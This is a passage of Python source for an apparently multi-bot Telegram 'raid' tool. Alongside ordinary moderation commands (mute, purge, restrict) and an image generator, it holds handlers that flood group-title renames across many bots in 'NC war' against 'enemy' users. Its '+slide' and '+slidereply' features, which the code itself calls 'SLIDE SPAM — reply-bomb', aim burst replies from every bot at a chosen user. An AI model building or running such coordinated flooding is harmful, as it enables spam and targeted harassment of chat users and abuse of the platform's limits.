        if not update.effective_user or not is_admin(update.effective_user.id):
            return
        if not update.effective_chat or not update.message:
            return
        if not _is_primary_bot(context):
            return
        raw  = (update.message.text or "").strip()
        base = _extract_base(raw, cmd_names, context)
        if not base:
            return await update.message.reply_text(f"Usage: {cmd_names[0]} <text>")
        chat_id = update.effective_chat.id
        bots    = [b for b in all_bot_instances if b is not None] or [context.bot]
        _last   = [""]
        def make_name():
            e1 = random.choice(sym_pool)
            e2 = random.choice(sym_pool)
            sf = make_suffix()
            if template == 0:
                c = f"{e1}{base}{e2}{sf}"
            elif template == 1:
                c = f"{e1}{e2}{base}{sf}"
            elif template == 2:
                c = f"{base}{e1}{e2}{sf}"
            else:
                c = f"{e1}{e2}{base}{e1}{sf}"
            c = c[:255]
            if c != _last[0]:
                _last[0] = c
            return c
        async def nc_loop(stop_event: asyncio.Event):
            await _blitz_engine(chat_id, bots, stop_event, make_name)
        await task_controller.start_task(chat_id, "nc", nc_loop)
        await update.message.reply_text(
            f"⚡ 💦{label} 𝐁𝐋𝐈𝐓𝐙 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
            f"🔥 2 parallel renames/bot · Ghost 25s · No stagger\nStop: /stop"
        )
    return handler


infernc_handler = _make_blitz_nc_handler(
    ("+infernc",  "💦infernc",  "/infernc"),  _INFERNO_SYMS, "🔥𝐈𝐍𝐅𝐄𝐑𝐍𝐂", template=0)
voidnc_handler  = _make_blitz_nc_handler(
    ("+voidnc",   "💦voidnc",   "/voidnc"),   _VOID_SYMS,   "🌑𝐕𝐎𝐈𝐃𝐍𝐂",  template=1)
stormnc_handler = _make_blitz_nc_handler(
    ("+stormnc",  "💦stormnc",  "/stormnc"),  _STORM_SYMS,  "⚡𝐒𝐓𝐎𝐑𝐌𝐍𝐂", template=2)
bloodnc_handler = _make_blitz_nc_handler(
    ("+bloodnc",  "💦bloodnc",  "/bloodnc"),  _BLOOD_SYMS,  "🩸𝐁𝐋𝐎𝐎𝐃𝐍𝐂", template=3)
divinenc_handler= _make_blitz_nc_handler(
    ("+divinenc", "💦divinenc", "/divinenc"), _DIVINE_SYMS, "👑𝐃𝐈𝐕𝐈𝐍𝐄𝐍𝐂",template=0)


_DRACO_TXT  = "𝑫𝑶𝑮"

_DRACO_POOLS = [
    ["🔥","💥","🌋","☄️","🔴","🟠"],
    ["⚡","🌩️","💫","✨","🌟","🌠"],
    ["💀","☠️","🌑","🖤","🕷️","🦇"],
    ["🌊","💧","🌀","🫧","🐚","🔵"],
    ["👑","⚜","🔱","💎","🏆","🌟"],
    ["🐉","🐍","🌋","🔱","⚡","🌀"],
    ["🩸","🗡️","⚔️","🔪","💔","☠️"],
    ["💎","🔷","🔹","💠","🌐","✨"],
    ["🌑","🌘","🌒","🌙","⭐","🌌"],
    ["⚡","🔱","👑","🌋","💥","🌟"],
]

_DRACO_TEMPLATES = [
    lambda e1,e2,t,s: f"{e1}{_DRACO_TXT}{t}{e2}{s}",
    lambda e1,e2,t,s: f"{e1}{_DRACO_TXT}{t}{e2}{s}",
    lambda e1,e2,t,s: f"{e1}{_DRACO_TXT}{e2}{t}{s}",
    lambda e1,e2,t,s: f"{e1}{e2}{t}{_DRACO_TXT}{s}",
    lambda e1,e2,t,s: f"{t}{_DRACO_TXT}{e1}{e2}{s}",
    lambda e1,e2,t,s: f"{e1}{t}{_DRACO_TXT}{e2}{s}",
    lambda e1,e2,t,s: f"{_DRACO_TXT}{e1}{t}{e2}{s}",
    lambda e1,e2,t,s: f"{e2}{_DRACO_TXT}{e1}{t}{s}",
    lambda e1,e2,t,s: f"{e1}{t}{_DRACO_TXT}{e2}{s}",
    lambda e1,e2,t,s: f"{e1}{_DRACO_TXT}{t}{e2}{s}",
]

def _make_DRACO_nc_handler(num: int, emoji_pool: list):
    cmd_names = (f"+DRACO{num}", f"💦DRACO{num}", f"/DRACO{num}")
    tmpl      = _DRACO_TEMPLATES[(num - 1) % len(_DRACO_TEMPLATES)]
    label     = f"𝐒𝐀𝐒𝐔𝐊𝐄{num}"

    async def handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not update.effective_user or not is_admin(update.effective_user.id):
            return
        if not update.effective_chat or not update.message:
            return
        if not _is_primary_bot(context):
            return
        raw  = (update.message.text or "").strip()
        base = _extract_base(raw, cmd_names, context)
        if not base:
            return await update.message.reply_text(f"Usage: {cmd_names[0]} <text>")
        chat_id = update.effective_chat.id
        bots    = [b for b in all_bot_instances if b is not None] or [context.bot]
        _last   = [""]
        def make_name():
            e1 = random.choice(emoji_pool)
            e2 = random.choice(emoji_pool)
            sf = make_suffix()
            c  = tmpl(e1, e2, base, sf)[:255]
            if c == _last[0]:
                c = tmpl(random.choice(emoji_pool), random.choice(emoji_pool), base, make_suffix())[:255]
            _last[0] = c
            return c
        async def nc_loop(stop_event: asyncio.Event):
            await _DRACO_hyperblitz_engine(chat_id, bots, stop_event, make_name)
        await task_controller.start_task(chat_id, "nc", nc_loop)
        e_preview = random.choice(emoji_pool)
        await update.message.reply_text(
            f"⚡ {label} 𝐇𝐘𝐏𝐄𝐑𝐁𝐋𝐈𝐓𝐙 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
            f"{e_preview} 4x concurrent · Ghost floods (≤99s) skipped · No long pauses\n"
            f"Stop: /stop"
        )
    return handler

DRACO1_handler  = _make_DRACO_nc_handler(1,  _DRACO_POOLS[0])
DRACO2_handler  = _make_DRACO_nc_handler(2,  _DRACO_POOLS[1])
DRACO3_handler  = _make_DRACO_nc_handler(3,  _DRACO_POOLS[2])
DRACO4_handler  = _make_DRACO_nc_handler(4,  _DRACO_POOLS[3])
DRACO5_handler  = _make_DRACO_nc_handler(5,  _DRACO_POOLS[4])
DRACO6_handler  = _make_DRACO_nc_handler(6,  _DRACO_POOLS[5])
DRACO7_handler  = _make_DRACO_nc_handler(7,  _DRACO_POOLS[6])
DRACO8_handler  = _make_DRACO_nc_handler(8,  _DRACO_POOLS[7])
DRACO9_handler  = _make_DRACO_nc_handler(9,  _DRACO_POOLS[8])
DRACO10_handler = _make_DRACO_nc_handler(10, _DRACO_POOLS[9])


_POLLINATIONS_URL = (
    "https://image.pollinations.ai/prompt/{prompt}"
    "?width=1024&height=1024&model=flux&nologo=true&enhance=true"
)

def _download_image_sync(prompt: str) -> bytes:
    encoded = urllib.parse.quote(prompt, safe="")
    url = _POLLINATIONS_URL.format(prompt=encoded)
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=60) as r:
        return r.read()

async def aiimg_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +aiimg <prompt>  or  /aiimg <prompt>
    Generates an AI image using Pollinations.ai (free, no API key needed).
    Sends the image directly to the current chat.

    Examples:
      +aiimg anime girl with blue hair
      +aiimg dark warrior in rain cinematic
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    prompt = _extract_base(raw, ("+aiimg", "💦aiimg", "/aiimg"), context)
    if not prompt:
        return await update.message.reply_text(
            "Usage: +aiimg <prompt>\n"
            "Example: +aiimg anime girl with blue hair glowing eyes"
        )

    wait_msg = await update.message.reply_text(
        f"🎨 Generating AI image…\n"
        f"📝 Prompt: {prompt[:80]}"
    )
    loop = asyncio.get_event_loop()
    try:
        img_bytes = await asyncio.wait_for(
            loop.run_in_executor(None, _download_image_sync, prompt),
            timeout=70,
        )
    except asyncio.TimeoutError:
        await wait_msg.edit_text("❌ Generation timed out. Try a simpler prompt.")
        return
    except Exception as e:
        await wait_msg.edit_text(f"❌ Failed: {e}")
        return

    img_file = io.BytesIO(img_bytes)
    img_file.name = "ai_image.jpg"
    bot = all_bot_instances[0] if all_bot_instances else context.bot
    try:
        await bot.send_photo(
            chat_id=update.effective_chat.id,
            photo=img_file,
            caption=(
                f"🎨 *AI Image*\n"
                f"📝 {prompt[:120]}\n\n"
                f"💦 𝘣𝘺 𝐒𝐚𝐬𝐮𝐤𝐞 ⚡"
            ),
            parse_mode="Markdown",
        )
        await wait_msg.delete()
    except Exception as e:
        await wait_msg.edit_text(f"❌ Failed to send image: {e}")


async def leave_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /leave — Makes ALL bots leave the current group chat.
    Primary bot sends confirmation before leaving.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]

    try:
        await update.message.reply_text(
            f"💦 𝐋𝐄𝐀𝐕𝐈𝐍𝐆 𝐆𝐂 ({len(bots)} bots)\n"
            f"Bye bye 💦🌊"
        )
    except Exception:
        pass

    await asyncio.sleep(0.5)

    await task_controller.stop_all_for_chat(chat_id)
    known_chats.discard(chat_id)
    save_groups(known_chats)

    async def _leave_one(bot):
        try:
            await bot.leave_chat(chat_id)
        except Exception:
            pass

    await asyncio.gather(*[_leave_one(bot) for bot in bots], return_exceptions=True)


async def mute_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /mute — Toggle: when ON, every message from non-admins is deleted immediately.
    The bot must have delete_messages permission.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    chat_id = update.effective_chat.id
    if chat_id in mute_chats:
        mute_chats.discard(chat_id)
        await update.message.reply_text("🔊 💦 𝐌𝐔𝐓𝐄 𝐎𝐅𝐅 — Messages flowing again")
    else:
        mute_chats.add(chat_id)
        await update.message.reply_text(
            "🔇 💦 𝐌𝐔𝐓𝐄 𝐎𝐍 — All incoming msgs will be deleted\n"
            "Run /mute again to turn off"
        )


async def purge_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /purge          → reply karo kisi message pe, us message se /purge tak sab delete
    /purge [n]      → last n messages delete (max 100)
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    chat_id = update.effective_chat.id
    purge_msg_id = update.message.message_id

    # Case 1: /purge [n] — delete last n messages
    if context.args:
        try:
            n = min(int(context.args[0]), 100)
        except ValueError:
            return await update.message.reply_text("❌ Usage: /purge [number]  ya reply karo kisi message pe")
        to_delete = list(range(purge_msg_id - n, purge_msg_id + 1))
        deleted = 0
        for i in range(0, len(to_delete), 100):
            batch = to_delete[i:i+100]
            try:
                results = await update.effective_chat.delete_messages(batch)
                deleted += len(batch)
            except Exception:
                for mid in batch:
                    try:
                        await update.effective_chat.bot.delete_message(chat_id, mid)
                        deleted += 1
                    except Exception:
                        pass
        confirm = await update.message.chat.send_message(f"🗑️ 💦 {deleted} messages purge ho gaye!")
        await asyncio.sleep(3)
        try:
            await confirm.delete()
        except Exception:
            pass
        return

    # Case 2: reply to a message → delete from that message to /purge command
    if not update.message.reply_to_message:
        return await update.message.reply_text(
            "❌ Kisi message pe reply karke /purge likho\n"
            "ya last N delete ke liye: /purge 50"
        )

    from_msg_id = update.message.reply_to_message.message_id
    to_delete = list(range(from_msg_id, purge_msg_id + 1))
    deleted = 0
    for i in range(0, len(to_delete), 100):
        batch = to_delete[i:i+100]
        try:
            await update.effective_chat.delete_messages(batch)
            deleted += len(batch)
        except Exception:
            for mid in batch:
                try:
                    await update.effective_chat.bot.delete_message(chat_id, mid)
                    deleted += 1
                except Exception:
                    pass
    confirm = await update.message.chat.send_message(f"🗑️ 💦 {deleted} messages purge ho gaye!")
    await asyncio.sleep(3)
    try:
        await confirm.delete()
    except Exception:
        pass


async def ncdel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /ncdel — TOGGLE.
    When ON: every NEW_CHAT_TITLE service message from a non-admin user
    is immediately deleted. So if an enemy bot/user tries to NC (change
    the group title), their service message ("X changed group name to Y")
    is wiped instantly — making their NC invisible.
    Bot needs delete_messages admin right.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    chat_id = update.effective_chat.id
    if chat_id in ncdel_chats:
        ncdel_chats.discard(chat_id)
        await update.message.reply_text(
            "🟢 💦 𝐍𝐂𝐃𝐄𝐋 𝐎𝐅𝐅 — Enemy NC msgs will no longer be deleted"
        )
    else:
        ncdel_chats.add(chat_id)
        await update.message.reply_text(
            "🗑 💦 𝐍𝐂𝐃𝐄𝐋 𝐎𝐍 — Every enemy NC service msg will be deleted instantly\n"
            "Run /ncdel again to turn off"
        )


async def ncwar_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /ncwar <text>
    Starts hyperfire NC with our text AND listens for title changes:
    the moment an enemy changes the title, all bots immediately override it back.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("/ncwar", "+ncwar", "💦ncwar"), context)
    if not base:
        return await update.message.reply_text("Usage: /ncwar <your text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]

    ncwar_targets[chat_id] = base
    _last = [""]

    def make_name():
        return _build_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _hyperfire_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "ncwar", nc_loop)
    await update.message.reply_text(
        f"⚔️ 💦𝐍𝐂𝐖𝐀𝐑 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
        f"🛡️ Overriding enemy NC with: {base[:40]}\n"
        f"⚡ Hyperfire + instant title-change revert\n"
        f"Stop: /stopncwar"
    )


async def stopncwar_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    ncwar_targets.pop(chat_id, None)
    stopped = await task_controller.stop_task(chat_id, "ncwar")
    if stopped:
        await update.message.reply_text("🛑 💦 𝐍𝐂𝐖𝐀𝐑 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No ncwar running here.")


async def gclist_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /gclist — Lists all group chat IDs the bot has seen.
    Also tries to fetch the current title for each group.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message:
        return

    if not known_chats:
        return await update.message.reply_text("💦 No groups known yet.")

    lines = [f"💦 𝐊𝐍𝐎𝐖𝐍 𝐆𝐂𝐒 ({len(known_chats)})\n"]
    bot = context.bot
    for cid in list(known_chats):
        try:
            chat = await bot.get_chat(cid)
            title = chat.title or "—"
        except Exception:
            title = "?"
        status_icons = []
        if cid in mute_chats:
            status_icons.append("🔇")
        if cid in ncdel_chats:
            status_icons.append("🗑")
        if cid in ncwar_targets:
            status_icons.append("⚔️")
        if cid in autoreact_chats:
            status_icons.append("😂")
        icons = " ".join(status_icons)
        lines.append(f"• {title[:35]} {icons}\n  ID: {cid}")

    await update.message.reply_text("\n".join(lines))


_NO_PERMS = ChatPermissions(
    can_send_messages=False,
    can_send_audios=False,
    can_send_documents=False,
    can_send_photos=False,
    can_send_videos=False,
    can_send_video_notes=False,
    can_send_voice_notes=False,
    can_send_polls=False,
    can_send_other_messages=False,
    can_add_web_page_previews=False,
    can_change_info=False,
    can_invite_users=False,
    can_pin_messages=False,
)
_ALL_PERMS = ChatPermissions(
    can_send_messages=True,
    can_send_audios=True,
    can_send_documents=True,
    can_send_photos=True,
    can_send_videos=True,
    can_send_video_notes=True,
    can_send_voice_notes=True,
    can_send_polls=True,
    can_send_other_messages=True,
    can_add_web_page_previews=True,
    can_change_info=False,
    can_invite_users=True,
    can_pin_messages=False,
)


async def restrict_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /restrict — Reply to a user's message → restrict all their permissions.
    Bot must be admin with restrict_members right.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    target = None
    if update.message.reply_to_message and update.message.reply_to_message.from_user:
        target = update.message.reply_to_message.from_user
    elif context.args:
        try:
            target_id = int(context.args[0])
        except ValueError:
            return await update.message.reply_text("Usage: /restrict (reply to user)")
        try:
            target = await context.bot.get_chat_member(update.effective_chat.id, target_id)
            target = target.user
        except Exception:
            return await update.message.reply_text("❌ Could not find that user.")

    if not target:
        return await update.message.reply_text("Usage: /restrict (reply to a message)")

    if is_admin(target.id):
        return await update.message.reply_text("❌ Cannot restrict an admin.")

    try:
        await context.bot.restrict_chat_member(
            update.effective_chat.id,
            target.id,
            permissions=_NO_PERMS,
        )
        name = target.first_name or str(target.id)
        await update.message.reply_text(
            f"🔒 💦 @{target.username or name} restricted\n"
            f"All permissions removed. /unrestrict to restore."
        )
    except Forbidden:
        await update.message.reply_text("❌ Bot lacks restrict_members permission.")
    except BadRequest as e:
        await update.message.reply_text(f"❌ Error: {e}")


async def unrestrict_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /unrestrict — Reply to a restricted user → restore all normal permissions.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return

    target = None
    if update.message.reply_to_message and update.message.reply_to_message.from_user:
        target = update.message.reply_to_message.from_user
    elif context.args:
        try:
            target_id = int(context.args[0])
            member = await context.bot.get_chat_member(update.effective_chat.id, target_id)
            target = member.user
        except Exception:
            return await update.message.reply_text("Usage: /unrestrict (reply to user)")

    if not target:
        return await update.message.reply_text("Usage: /unrestrict (reply to a message)")

    try:
        await context.bot.restrict_chat_member(
            update.effective_chat.id,
            target.id,
            permissions=_ALL_PERMS,
        )
        name = target.first_name or str(target.id)
        await update.message.reply_text(
            f"🔓 💦 @{target.username or name} unrestricted\n"
            f"All permissions restored."
        )
    except Forbidden:
        await update.message.reply_text("❌ Bot lacks restrict_members permission.")
    except BadRequest as e:
        await update.message.reply_text(f"❌ Error: {e}")


_REACT_RANDOM = [
    "👍","❤️","🔥","🥰","👏","😁","🤔","🤯","😱","🤩",
    "🎉","💯","🦄","⚡","🌚","💫","🏆","😎","👾","🫡",
    "🎃","🎄","🎆","✨","🍓","🍾","💋","🙏","👀","🫶",
]
_REACT_HEART = [
    "❤️","🧡","💛","💚","💙","💜","🖤","🤍","🤎","❤️‍🔥",
    "💝","💖","💗","💓","💞","💕","💘","💟","🫀","🥰",
]
_REACT_BOOM = [
    "🔥","⚡","💥","🤯","😱","🏆","👊","💣","🤩","🚀",
    "🎯","💫","⭐","🌟","😈","👑","🦁","🐉","🔱","⚔️",
]


async def _do_react_one(bot, chat_id: int, msg_id: int, emoji: str):
    try:
        await bot.set_message_reaction(
            chat_id,
            msg_id,
            reaction=[ReactionTypeEmoji(emoji=emoji)],
            is_big=False,
        )
    except Exception:
        pass

async def _do_react(bots: list, chat_id: int, msg_id: int, style: str):
    if style == "heart":
        emoji = random.choice(_REACT_HEART)
    elif style == "boom":
        emoji = random.choice(_REACT_BOOM)
    elif style == "custom":
        emoji = custom_react_emojis.get(chat_id, "💦")
    else:
        emoji = random.choice(_REACT_RANDOM)
    await asyncio.gather(
        *[_do_react_one(b, chat_id, msg_id, emoji) for b in bots],
        return_exceptions=True,
    )


async def autoreact_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +autoreact — Toggle: react to every incoming message with a random emoji.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if autoreact_chats.get(chat_id) == "random":
        autoreact_chats.pop(chat_id, None)
        await update.message.reply_text("😶 💦 𝐀𝐔𝐓𝐎𝐑𝐄𝐀𝐂𝐓 𝐎𝐅𝐅")
    else:
        autoreact_chats[chat_id] = "random"
        await update.message.reply_text(
            "😂 💦 𝐀𝐔𝐓𝐎𝐑𝐄𝐀𝐂𝐓 𝐎𝐍 — Reacting to every message\n"
            "+autoreact again to off · /stopreact to stop"
        )


async def heartreact_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +heartreact — Toggle: react to every message with a heart emoji.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if autoreact_chats.get(chat_id) == "heart":
        autoreact_chats.pop(chat_id, None)
        await update.message.reply_text("😶 💦 𝐇𝐄𝐀𝐑𝐓𝐑𝐄𝐀𝐂𝐓 𝐎𝐅𝐅")
    else:
        autoreact_chats[chat_id] = "heart"
        await update.message.reply_text(
            "❤️ 💦 𝐇𝐄𝐀𝐑𝐓𝐑𝐄𝐀𝐂𝐓 𝐎𝐍 — Hearts on every message\n"
            "+heartreact again to off · /stopreact to stop"
        )


async def boomreact_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +boomreact — Toggle: react to every message with fire/hype emojis.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if autoreact_chats.get(chat_id) == "boom":
        autoreact_chats.pop(chat_id, None)
        await update.message.reply_text("😶 💦 𝐁𝐎𝐎𝐌𝐑𝐄𝐀𝐂𝐓 𝐎𝐅𝐅")
    else:
        autoreact_chats[chat_id] = "boom"
        await update.message.reply_text(
            "🔥 💦 𝐁𝐎𝐎𝐌𝐑𝐄𝐀𝐂𝐓 𝐎𝐍 — Fire emojis on every message\n"
            "+boomreact again to off · /stopreact to stop"
        )


async def stopreact_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if chat_id in autoreact_chats:
        autoreact_chats.pop(chat_id)
        custom_react_emojis.pop(chat_id, None)
        await update.message.reply_text("😶 💦 𝐀𝐔𝐓𝐎 𝐑𝐄𝐀𝐂𝐓 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No auto react active here.")


async def customreact_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +customreact <emoji>
    React to every incoming message with your chosen emoji.
    +customreact (no emoji) → off.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    chat_id = update.effective_chat.id
    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+customreact", "💦customreact", "/customreact"), context)

    if not base:
        if autoreact_chats.get(chat_id) == "custom":
            autoreact_chats.pop(chat_id)
            custom_react_emojis.pop(chat_id, None)
            return await update.message.reply_text("😶 💦 𝐂𝐔𝐒𝐓𝐎𝐌 𝐑𝐄𝐀𝐂𝐓 𝐎𝐅𝐅")
        return await update.message.reply_text("Usage: +customreact <emoji>  e.g. +customreact 🔥")

    emoji_char = base.split()[0]
    custom_react_emojis[chat_id] = emoji_char
    autoreact_chats[chat_id] = "custom"
    await update.message.reply_text(
        f"✨ 💦 𝐂𝐔𝐒𝐓𝐎𝐌 𝐑𝐄𝐀𝐂𝐓 𝐎𝐍  →  {emoji_char}\n"
        f"Every incoming msg gets reacted with {emoji_char}\n"
        f"+customreact or /stopreact to turn off"
    )


async def setmenuphoto_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /setmenuphoto — Reply to a photo (or send a photo with this caption).
    Saves the file_id so every /start and /help sends that photo with the menu.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message:
        return

    ref = update.message.reply_to_message or update.message

    photo    = ref.photo[-1]         if ref.photo    else None
    doc_img  = (
        ref.document if ref.document and ref.document.mime_type
        and ref.document.mime_type.startswith("image/") else None
    )

    if not photo and not doc_img:
        return await update.message.reply_text("❌ Reply to a photo or send a photo with /setmenuphoto")

    _menu_media.clear()
    if photo:
        _menu_media["photo_id"] = photo.file_id
    else:
        _menu_media["document_id"] = doc_img.file_id
    save_menu_media(_menu_media)
    await update.message.reply_text("🖼 𝐌𝐄𝐍𝐔 𝐏𝐇𝐎𝐓𝐎 𝐒𝐄𝐓 ✅\n/start or /help will now send this photo.")


async def setmenuvideo_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /setmenuvideo — Reply to a video (or send a video with this caption).
    Saves the file_id so every /start and /help sends that video with the menu.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message:
        return

    ref = update.message.reply_to_message or update.message

    video  = ref.video     if ref.video     else None
    anim   = ref.animation if ref.animation else None
    doc_vid = (
        ref.document if ref.document and ref.document.mime_type
        and ref.document.mime_type.startswith("video/") else None
    )

    if not video and not anim and not doc_vid:
        return await update.message.reply_text("❌ Reply to a video/GIF or send one with /setmenuvideo")

    _menu_media.clear()
    if video:
        _menu_media["video_id"] = video.file_id
    elif anim:
        _menu_media["animation_id"] = anim.file_id
    else:
        _menu_media["document_id"] = doc_vid.file_id
    save_menu_media(_menu_media)
    await update.message.reply_text("🎥 𝐌𝐄𝐍𝐔 𝐕𝐈𝐃𝐄𝐎 𝐒𝐄𝐓 ✅\n/start or /help will now send this video.")


async def clearmenu_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /clearmenu — Remove any attached photo/video from the menu.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message:
        return

    _menu_media.clear()
    save_menu_media(_menu_media)
    await update.message.reply_text("🗑 💦 𝐌𝐄𝐍𝐔 𝐌𝐄𝐃𝐈𝐀 𝐂𝐋𝐄𝐀𝐑𝐄𝐃 — Menu will send text only.")


SLIDE_TEXTS = [
    "💦", "🌊💦", "💦🌊💦", "⚡💦⚡",
    "💦 ִֶָ𓂃 ࣪˖", "🔥💦🔥", "👀💦",
    "💦💦💦", "🌊🌊🌊", "⚡⚡⚡",
    "🫧💦🫧", "💧💧💧", "💦😈💦",
    "🌊⚡🌊", "💦👑💦", "🔥🌊🔥",
]

async def _slide_reply_burst(bot, chat_id: int, message_id: int, count: int = 6):
    """Fire `count` rapid replies to a specific message using one bot."""
    for i in range(count):
        text = random.choice(SLIDE_TEXTS)
        try:
            await bot.send_message(
                chat_id,
                text,
                reply_to_message_id=message_id,
            )
        except (RetryAfter, Forbidden, BadRequest):
            break
        except Exception:
            pass
        await asyncio.sleep(0)


async def slidereply_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +slidereply — Reply to a user's message to set them as the slide-reply target.
    Every message they send after that gets a rapid burst of replies from all bots.
    +slidereply again (while active) toggles it off.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    chat_id = update.effective_chat.id

    target_user = None
    if update.message.reply_to_message and update.message.reply_to_message.from_user:
        target_user = update.message.reply_to_message.from_user
    elif context.args:
        try:
            uid_arg = int(context.args[0])
            slide_reply_targets[chat_id] = uid_arg
            await update.message.reply_text(
                f"💬 💦𝐒𝐋𝐈𝐃𝐄𝐑𝐄𝐏𝐋𝐘 𝐎𝐍\n"
                f"🎯 Target UID: {uid_arg}\n"
                f"Every msg from them → superfast burst replies\n"
                f"+slidereply or /stopslidereply to stop"
            )
            return
        except ValueError:
            pass

    if target_user is None:
        if chat_id in slide_reply_targets:
            slide_reply_targets.pop(chat_id)
            return await update.message.reply_text("💬 💦 𝐒𝐋𝐈𝐃𝐄𝐑𝐄𝐏𝐋𝐘 𝐎𝐅𝐅")
        return await update.message.reply_text("Usage: +slidereply (reply to target user's message)")

    if is_admin(target_user.id):
        return await update.message.reply_text("❌ Cannot target an admin.")

    if slide_reply_targets.get(chat_id) == target_user.id:
        slide_reply_targets.pop(chat_id)
        return await update.message.reply_text(
            f"💬 💦 𝐒𝐋𝐈𝐃𝐄𝐑𝐄𝐏𝐋𝐘 𝐎𝐅𝐅 — @{target_user.username or target_user.first_name}"
        )

    slide_reply_targets[chat_id] = target_user.id
    name = target_user.username or target_user.first_name or str(target_user.id)
    await update.message.reply_text(
        f"💬 💦𝐒𝐋𝐈𝐃𝐄𝐑𝐄𝐏𝐋𝐘 𝐎𝐍\n"
        f"🎯 Target: @{name}\n"
        f"Every msg from them → superfast burst replies\n"
        f"+slidereply (reply again) or /stopslidereply to stop"
    )


async def stopslidereply_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if chat_id in slide_reply_targets:
        slide_reply_targets.pop(chat_id)
        await update.message.reply_text("💬 💦 𝐒𝐋𝐈𝐃𝐄𝐑𝐄𝐏𝐋𝐘 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No slidereply active here.")


_SLIDE_SYMS = [
    "꧁", "꧂", "⟡", "✦", "◈", "✧", "⊹", "✶", "⋆", "꩜",
    "⌬", "◉", "⧖", "⬡", "⬢", "⍟", "⎔", "⏣", "☽", "☾",
    "⚡", "🔥", "💫", "⚜", "🌟", "💠", "🔮", "🌀", "👑", "💎",
    "⚔", "🛡", "🎯", "🎭", "🎨", "🌸", "🦋", "🌊", "🎪", "🎬",
    "꫁", "ꫂ", "⟣", "⟢", "⟤", "⟥", "⊛", "⊜", "⍣", "⍤",
]

async def plus_slide(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +slide <text>
    ─────────────────────────────────────────────────────────
    SLIDE SPAM — reply-bomb with all bots + modern symbols.

    • Reply to any message → all bots reply to THAT message
    • Each bot picks a random modern symbol pair each time
    • Fires as fast as possible across all 10 bots in parallel
    • /stop stops it like any other task

    Example:
      +slide gn         (while replying to a user's message)
    ─────────────────────────────────────────────────────────
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not _is_primary_bot(context):
        return
    if not update.effective_chat or not update.message:
        return
    if not update.message.reply_to_message:
        return await update.message.reply_text(
